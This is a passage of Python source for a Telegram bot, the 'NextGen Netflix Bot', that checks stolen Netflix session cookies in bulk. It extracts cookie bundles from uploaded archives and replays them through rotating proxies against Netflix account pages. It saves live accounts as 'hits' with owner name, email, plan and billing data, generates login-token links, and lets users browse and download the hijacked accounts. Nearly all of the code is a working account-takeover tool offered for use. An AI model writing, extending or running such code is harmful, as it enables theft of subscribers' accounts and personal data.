    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            target = (dest_dir / member.filename).resolve()
            if not str(target).startswith(str(dest_resolved) + os.sep):
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(member) as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if target.suffix.lower() in {".txt", ".json"}:
                extracted.append(target)
    return extracted


def check_single_bundle(bundle: dict, config: dict, source_name: str = "") -> dict | None:
    netscape = bundle.get("netscape_text", "")
    cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape)
    if not has_required_netflix_cookies(cookies):
        return None
    proxies = load_proxies()
    retries = max(1, int(config.get("retries", {}).get("error_proxy_attempts", 2)))
    timeout = int(config.get("performance", {}).get("request_timeout_seconds", 12))
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Language": "en-US,en;q=0.9",
    }
    urls = [
        "https://www.netflix.com/YourAccount",
        "https://www.netflix.com/account/membership",
    ]
    response_text = None
    status_code = None
    for _ in range(retries):
        proxy = random.choice(proxies) if proxies else None
        s = requests.Session()
        for k, v in cookies.items():
            s.cookies.set(k, v, domain=".netflix.com", path="/")
        for url in urls:
            try:
                r = s.get(url, headers=headers, proxies=proxy, timeout=timeout, allow_redirects=True)
                status_code = r.status_code
                final_url = str(r.url or "").lower()
                if status_code == 200 and r.text and "/login" not in final_url:
                    response_text = r.text
                    break
            except Exception:
                continue
        if response_text:
            break
    if status_code != 200 or not response_text:
        return None
    info = extract_info(response_text)
    if not info and ("netflixid" not in response_text.lower() and "accountownername" not in response_text.lower()):
        return None
    subscribed = is_subscribed_account(info)
    plan_key, plan_label = derive_plan_info(info, subscribed)
    if plan_key not in ALLOWED_PLANS and not is_current_subscription(info):
        return None
    if plan_key not in ALLOWED_PLANS:
        plan_key = "premium"
        plan_label = ALLOWED_PLANS[plan_key]
    nftoken_data, _ = create_nftoken(cookies, attempts=1)
    links = build_nftoken_links((nftoken_data or {}).get("token"), NFTOKEN_MODE)
    country = (decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
    email = decode_netflix_value(info.get("email")) or (Path(source_name).stem if source_name else "unknown")
    acc_id = hashlib.sha1(f"{email}:{country}:{plan_key}:{source_name}".encode("utf-8")).hexdigest()[:12]
    out_dir = VAULT_DIR / re.sub(r"[^A-Za-z0-9_-]", "_", country) / plan_key
    out_dir.mkdir(parents=True, exist_ok=True)
    hit_file = out_dir / f"{acc_id}.txt"
    lines = [
        "HIT 👇 :",
        f"Source: {source_name or 'upload'}",
        f"Name: {normalize_output_value(info.get('accountOwnerName'))}",
        f"Email: {email}",
        f"Country: {country}",
        f"Plan: {plan_label}",
        f"Member Since: {format_member_since(info.get('memberSince'))}",
        f"Next Billing: {format_display_date(info.get('nextBillingDate'))}",
        f"Price: {normalize_output_value(info.get('planPrice'), 'N/A')}",
        f"Quality: {normalize_output_value(info.get('videoQuality'))}",
    ]
    for label, url in links:
        lines.append(f"{label}: {url}")
    lines.extend(["", netscape.strip(), ""])
    write_text_file_safely(str(hit_file), "\n".join(lines))
    return {
        "id": acc_id,
        "user": normalize_output_value(info.get("accountOwnerName"), "Unknown"),
        "email": email,
        "country": country,
        "country_display": format_country_with_flag(country),
        "plan_key": plan_key,
        "plan": plan_label,
        "price": normalize_output_value(info.get("planPrice"), "N/A"),
        "created": format_member_since(info.get("memberSince")),
        "expiry": format_display_date(info.get("nextBillingDate")),
        "method": "Cookie",
        "quality": normalize_output_value(info.get("videoQuality"), "Unknown"),
        "screens": "?",
        "profiles": normalize_output_value(info.get("profilesDisplay"), "None"),
        "status": "Active",
        "file_path": str(hit_file),
        "links": links,
        "updated_at": datetime.now(timezone.utc).isoformat(),
    }


def render_progress_ui(
    job_id: str,
    checked: int,
    total: int,
    hits: int,
    started_at: float,
    ping_ms: float | None,
    frame_idx: int,
    file_idx: int = 0,
    file_total: int = 0,
    current_file: str = "",
    stage: str = "Extracting",
) -> str:
    frames = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
    spinner = frames[frame_idx % len(frames)]
    pct = (checked / total * 100.0) if total else 0.0
    filled = int(round(pct / 10.0))
    bar = "█" * filled + "░" * (10 - filled)
    elapsed = max(0.5, time.monotonic() - started_at)
    rate_per_sec = checked / elapsed if checked > 0 else 0.0
    cpm = rate_per_sec * 60.0
    rem = max(0, total - checked)
    eta_sec = (rem / rate_per_sec) if rate_per_sec > 0 else 0.0
    eta_str = str(timedelta(seconds=int(eta_sec))) if rate_per_sec > 0 else "Estimating..."
    ping_str = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    file_line = f"• File: <code>{_escape_html(current_file)}</code> ({file_idx}/{file_total})\n" if file_total else ""
    return (
        f"{spinner} <b>NextGen Checking Engine</b> <code>{job_id}</code>\n"
        f"• Stage: <b>{_escape_html(stage)}</b>\n"
        f"{file_line}"
        f"<code>[{bar}]</code> <b>{pct:.1f}%</b> ({checked}/{total})\n"
        f"• Region: <b>{REGION_LABEL}</b> | Ping: <b>{ping_str}</b>\n"
        f"• Speed: <b>{cpm:.1f} CPM</b> | ETA: <b>{eta_str}</b>\n"
        f"• Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)\n"
        f"• VPS Hits: <code>{VAULT_DIR}</code> | Active Hits: <b>{hits}</b>"
    )


def format_account_card(rec: dict, idx: int, total: int) -> str:
    links_txt = "\n".join(f"• <a href=\"{url}\">{label}</a>" for label, url in rec.get("links", []))
    links_block = f"\n🔗 <b>NF Links:</b>\n{links_txt}" if links_txt else ""
    return (
        f"━━━━━━━━━━━━━━━━━━ ({idx + 1}/{total})\n"
        f"👤 User: <code>{_escape_html(rec['user'])}</code>\n"
        f"📧 Email: <code>{_escape_html(rec['email'])}</code>\n"
        f"🚩 Country: {_escape_html(rec['country_display'])}\n"
        f"💳 Plan: <code>{_escape_html(rec['plan'])}</code>\n"
        f"💰 Price: <code>{_escape_html(rec['price'])}</code>\n"
        f"📅 Created: {_escape_html(rec['created'])}\n"
        f"⏳ Expiry: {_escape_html(rec['expiry'])}\n"
        f"🎬 Quality: <code>{_escape_html(rec['quality'])}</code>\n"
        f"🟢 Status: {_escape_html(rec['status'])}"
        f"{links_block}\n"
        "━━━━━━━━━━━━━━━━━━"
    )


def account_nav_keyboard(cty: str, plan_key: str, idx: int, total: int, acc_id: str) -> InlineKeyboardMarkup:
    prev_idx = (idx - 1) % total
    next_idx = (idx + 1) % total
    rows = [
        [
            InlineKeyboardButton("⬅️ Back", callback_data=f"accnav:{cty}:{plan_key}:{prev_idx}"),
            InlineKeyboardButton("Next ➡️", callback_data=f"accnav:{cty}:{plan_key}:{next_idx}"),
        ]
    ]
    if API_ID and API_HASH:
        rows.append([InlineKeyboardButton("Developer (API Auth)", callback_data=f"devauth:{acc_id}")])
    rows.append([
        InlineKeyboardButton("🌐 Countries", callback_data="back:cty"),
        InlineKeyboardButton("💳 Plans", callback_data=f"cty:{cty}"),
        InlineKeyboardButton("Developer Link", url=DEV_URL),
    ])
    return InlineKeyboardMarkup(rows)


async def run_check_job(app: Application, chat_id: int, input_path: Path, job_id: str) -> None:
    loop = asyncio.get_running_loop()
    work_dir = WORK_DIR / job_id
    work_dir.mkdir(parents=True, exist_ok=True)
    config, _ = load_config()
    config["nftoken"] = NFTOKEN_MODE

    started_at = time.monotonic()
    status_msg = await app.bot.send_message(
        chat_id,
        render_progress_ui(job_id, 0, 1, 0, started_at, None, 0),
        parse_mode=ParseMode.HTML,
    )

    state = {
        "checked": 0,
        "total": 0,
        "hits": 0,
        "file_idx": 0,
        "file_total": 0,
        "current_file": input_path.name,
        "stage": "Extracting ZIP",
        "done": False,
        "records": [],
        "zip_path": None,
    }

    def _worker():
        files = []
        if input_path.suffix.lower() == ".zip":
            files = safe_extract_zip(input_path, work_dir / "extracted")
        elif input_path.suffix.lower() in {".txt", ".json"}:
            files = [input_path]

        state["file_total"] = len(files)
        per_file_bundles = []
        for f in files:
            try:
                b_list = extract_netflix_cookie_bundles(f.read_text(encoding="utf-8", errors="ignore"))
                per_file_bundles.append((f, b_list))
                state["total"] += len(b_list)
            except Exception:
                continue

        state["stage"] = "Inspecting files (single-by-single)"
        hits = []
        workers = max(2, min(THREADS, 16))
        for idx, (f, b_list) in enumerate(per_file_bundles, start=1):
            state["file_idx"] = idx
            state["current_file"] = f.name
            if not b_list:
                continue
            with ThreadPoolExecutor(max_workers=workers) as pool:
                futs = [pool.submit(check_single_bundle, b, config, f.name) for b in b_list]
                for fut in futs:
                    state["checked"] += 1
                    try:
                        res = fut.result()
                        if res:
                            hits.append(res)
                            state["hits"] = len(hits)
                    except Exception:
                        continue

        state["stage"] = "Saving VPS hits & building ZIP"
        db = load_db()
        for rec in hits:
            db["accounts"][rec["id"]] = rec
        save_db(db)

        zip_path = None
        if hits:
            zip_path = ZIPS_DIR / f"hits_{job_id}.zip"
            with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rec in hits:
                    p = Path(rec["file_path"])
                    if p.exists():
                        zf.write(p, arcname=f"{rec['country']}/{rec['plan_key']}/{p.name}")
        state["records"] = hits
        state["zip_path"] = zip_path
        state["stage"] = "Complete"
        state["done"] = True

    worker_fut = loop.run_in_executor(None, _worker)
    frame = 0
    while not worker_fut.done():
        frame += 1
        ping_ms = await loop.run_in_executor(None, measure_ping_ms)
        try:
            await status_msg.edit_text(
                render_progress_ui(
                    job_id,
                    state["checked"],
                    state["total"],
                    state["hits"],
                    started_at,
                    ping_ms,
                    frame,
                    state["file_idx"],
                    state["file_total"],
                    state["current_file"],
                    state["stage"],
                ),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        await asyncio.sleep(1.5)

    await worker_fut
    ping_ms = await loop.run_in_executor(None, measure_ping_ms)
    try:
        await status_msg.edit_text(
            render_progress_ui(
                job_id,
                state["checked"],
                state["total"],
                state["hits"],
                started_at,
                ping_ms,
                frame + 1,
                state["file_idx"],
                state["file_total"],
                state["current_file"],
                state["stage"],
            )
            + "\n✅ <b>Scan Complete</b>",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass
    if state["zip_path"] and Path(state["zip_path"]).exists():
        with open(state["zip_path"], "rb") as zf:
            await app.bot.send_document(chat_id, document=zf, filename=Path(state["zip_path"]).name)
    shutil.rmtree(work_dir, ignore_errors=True)
    with JOB_LOCK:
        ACTIVE_JOBS.pop(job_id, None)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    ping_ms = await asyncio.get_running_loop().run_in_executor(None, measure_ping_ms)
    ping_txt = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    await update.message.reply_text(
        f"🚀 <b>NextGen Netflix Bot</b> ({REGION_LABEL} • {ping_txt})\n"
        f"Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)\n"
        f"Vault: <code>{VAULT_DIR}</code>\n"
        "Commands: /accounts, /stats, /zip, /auth, /help",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "/accounts — browse /vault/hits with Back & Next\n"
        "/stats — ping, CPM, compute & vault counts\n"
        "/zip — latest hits archive\n"
        "/proxies — test proxy.txt & keep live only\n"
        "/auth — authenticate developer API_ID & API_HASH",
        parse_mode=ParseMode.HTML,
    )


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
    ping_ms = await asyncio.get_running_loop().run_in_executor(None, measure_ping_ms)
    ping_txt = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    by_plan = {}
    for a in accs.values():
        by_plan[a["plan"]] = by_plan.get(a["plan"], 0) + 1
    lines = [
        f"Region: <b>{REGION_LABEL}</b> | Ping: <b>{ping_txt}</b>",
        f"Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)",
        f"Vault: <code>{VAULT_DIR}</code> | Hits: <b>{len(accs)}</b>",
    ]
    for k, v in sorted(by_plan.items()):
        lines.append(f"• {k}: <b>{v}</b>")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_proxies(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    raw_count = len(load_raw_proxies(proxy_file))
    if raw_count == 0:
        await update.message.reply_text("No proxies found in <code>proxy.txt</code>.", parse_mode=ParseMode.HTML)
        return
    msg = await update.message.reply_text(
        f"🧪 <b>BOULIZ Proxy Tester</b>: checking <b>{raw_count}</b> handles in <code>proxy.txt</code>...",
        parse_mode=ParseMode.HTML,
    )
    loop = asyncio.get_running_loop()
    live, dead, live_path = await loop.run_in_executor(
        None, lambda: check_proxy_file_live(proxy_file, threads=min(40, max(4, raw_count)), write_results=True)
    )
    text = (
        f"✅ <b>BOULIZ Proxy Check Complete</b>\n"
        f"• Live: <b>{len(live)}</b> | Dead: <b>{dead}</b>\n"
        f"• <code>proxy.txt</code> updated with <b>live handles only</b>."
    )
    await msg.edit_text(text, parse_mode=ParseMode.HTML)
    if live_path and live_path.exists() and len(live) > 0:
        with open(live_path, "rb") as f:
            await update.message.reply_document(document=f, filename=live_path.name)


async def cmd_zip(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    zips = sorted(ZIPS_DIR.glob("hits_*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
    if not zips:
        await update.message.reply_text("No hits zip generated yet.")
        return
    with open(zips[0], "rb") as f:
        await update.message.reply_document(document=f, filename=zips[0].name)


async def cmd_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
    if not accs:
        await update.message.reply_text(f"No active accounts found in {VAULT_DIR}.")
        return
    countries = sorted({a["country"] for a in accs.values()})
    buttons = [[InlineKeyboardButton(f"{country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")] for c in countries[:30]]
    await update.message.reply_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))


async def cmd_auth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not API_ID or not API_HASH:
        await update.message.reply_text("API_ID or API_HASH missing in Render env.")
        return
    sess_file = STORE_DIR / f"dev_session_{update.effective_user.id}.txt"
    if STRING_SESSION and not sess_file.exists():
        sess_file.write_text(STRING_SESSION, encoding="utf-8")
        await update.message.reply_text("Loaded STRING_SESSION from Render env. You can still send a phone number (+1...) to re-auth.")
    uid = update.effective_user.id
    AUTH_SESSIONS[uid] = {"step": "phone"}
    await update.message.reply_text("Send phone number in international format (+1...).")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    doc = update.message.document
    if not doc:
        return
    ext = Path(doc.file_name or "").suffix.lower()
    if ext not in {".zip", ".txt", ".json"}:
        await update.message.reply_text("Send .zip, .txt, or .json only.")
        return
    job_id = f"{int(time.time())}_{doc.file_unique_id[:6]}"
    local_path = UPLOADS_DIR / f"{job_id}{ext}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(local_path))
    with JOB_LOCK:
        ACTIVE_JOBS[job_id] = local_path
    asyncio.create_task(run_check_job(context.application, update.effective_chat.id, local_path, job_id))


async def handle_auth_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    state = AUTH_SESSIONS.get(uid)
    if not state:
        return
    text = (update.message.text or "").strip()
    if state["step"] == "phone":
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(text)
        AUTH_SESSIONS[uid] = {"step": "code", "client": client, "phone": text, "hash": sent.phone_code_hash}
        await update.message.reply_text("Code sent. Reply with the login code.")
    elif state["step"] == "code":
        client: TelegramClient = state["client"]
        try:
            await client.sign_in(state["phone"], text, phone_code_hash=state["hash"])
            (STORE_DIR / f"dev_session_{uid}.txt").write_text(client.session.save(), encoding="utf-8")
            await client.disconnect()
            AUTH_SESSIONS.pop(uid, None)
            await update.message.reply_text("Authenticated. Session saved to persistent store.")
        except Exception as e:
            await update.message.reply_text(f"Auth error: {e}")


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)

    if data.startswith("cty:"):
        cty = data.split(":", 1)[1]
        plans = sorted({a["plan_key"] for a in accs.values() if a["country"] == cty})
        buttons = [[InlineKeyboardButton(ALLOWED_PLANS[p], callback_data=f"pln:{cty}:{p}")] for p in plans if p in ALLOWED_PLANS]
        await q.edit_message_text(f"Country: <b>{cty}</b> — select plan:", parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("pln:"):
        _, cty, plan_key = data.split(":", 2)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        if not matching:
            await q.edit_message_text("No accounts in this bucket.")
            return
        rec = matching[0]
        await q.edit_message_text(
            format_account_card(rec, 0, len(matching)),
            parse_mode=ParseMode.HTML,
            reply_markup=account_nav_keyboard(cty, plan_key, 0, len(matching), rec["id"]),
        )

    elif data.startswith("accnav:"):
        _, cty, plan_key, idx_str = data.split(":", 3)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        if not matching:
            await q.edit_message_text("No accounts in this bucket.")
            return
        idx = int(idx_str) % len(matching)
        rec = matching[idx]
        await q.edit_message_text(
            format_account_card(rec, idx, len(matching)),
            parse_mode=ParseMode.HTML,
            reply_markup=account_nav_keyboard(cty, plan_key, idx, len(matching), rec["id"]),
        )

    elif data == "back:cty":
        countries = sorted({a["country"] for a in accs.values()})
        if not countries:
            await q.edit_message_text(f"No active accounts found in {VAULT_DIR}.")
            return
        buttons = [[InlineKeyboardButton(f"{country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")] for c in countries[:30]]
        await q.edit_message_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("devauth:"):
        acc_id = data.split(":", 1)[1]
        uid = q.from_user.id
        sess_file = STORE_DIR / f"dev_session_{uid}.txt"
        session_str = ""
        if sess_file.exists():
            session_str = sess_file.read_text(encoding="utf-8").strip()
        elif STRING_SESSION:
            session_str = STRING_SESSION
            sess_file.write_text(session_str, encoding="utf-8")
        if not session_str:
            await q.message.reply_text("Run /auth or set STRING_SESSION in Render env first.")
            return
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        await client.disconnect()
        await q.message.reply_text(f"Developer session active: <code>{me.id}</code> for account <code>{acc_id}</code>.", parse_mode=ParseMode.HTML)


async def _start_render_port_server() -> asyncio.AbstractServer:
    async def _handle_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            await reader.read(1024)
            body = json.dumps({"status": "ok", "region": REGION_LABEL, "compute": COMPUTE_PLAN_NAME, "threads": THREADS}).encode("utf-8")
            resp = (
                b"HTTP/1.1 200 OK\r\n"
                b"Content-Type: application/json\r\n"
                + f"Content-Length: {len(body)}\r\n".encode("ascii")
                + b"Connection: close\r\n\r\n"
                + body
            )
            writer.write(resp)
            await writer.drain()
        except Exception:
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    server = await asyncio.start_server(_handle_client, host="0.0.0.0", port=PORT)
    return server


async def _vault_watcher(app: Application) -> None:
    while True:
        await asyncio.sleep(30)
        try:
            await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
        except Exception:
            pass


async def post_init(app: Application) -> None:
    app.bot_data["health_server"] = await _start_render_port_server()
    app.bot_data["vault_watcher"] = asyncio.create_task(_vault_watcher(app))
    await app.bot.set_my_commands([
        BotCommand("start", "Start bot & region info"),
        BotCommand("accounts", "Browse /vault/hits with Back/Next"),
        BotCommand("stats", "Ping, CPM & compute stats"),
        BotCommand("zip", "Download latest hits zip"),
        BotCommand("proxies", "Test proxy.txt & keep live only"),
        BotCommand("auth", "Developer API auth"),
        BotCommand("help", "Command list"),
    ])


async def post_shutdown(app: Application) -> None:
    watcher = app.bot_data.get("vault_watcher")
    if watcher:
        watcher.cancel()
        try:
            await watcher
        except asyncio.CancelledError:
            pass
    srv = app.bot_data.get("health_server")
    if srv:
        srv.close()
        await srv.wait_closed()


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required")
    create_base_folders()
    scan_vault_hits_structure()
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).post_shutdown(post_shutdown).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("accounts", cmd_accounts))
    app.add_handler(CommandHandler("auth", cmd_auth))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_auth_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
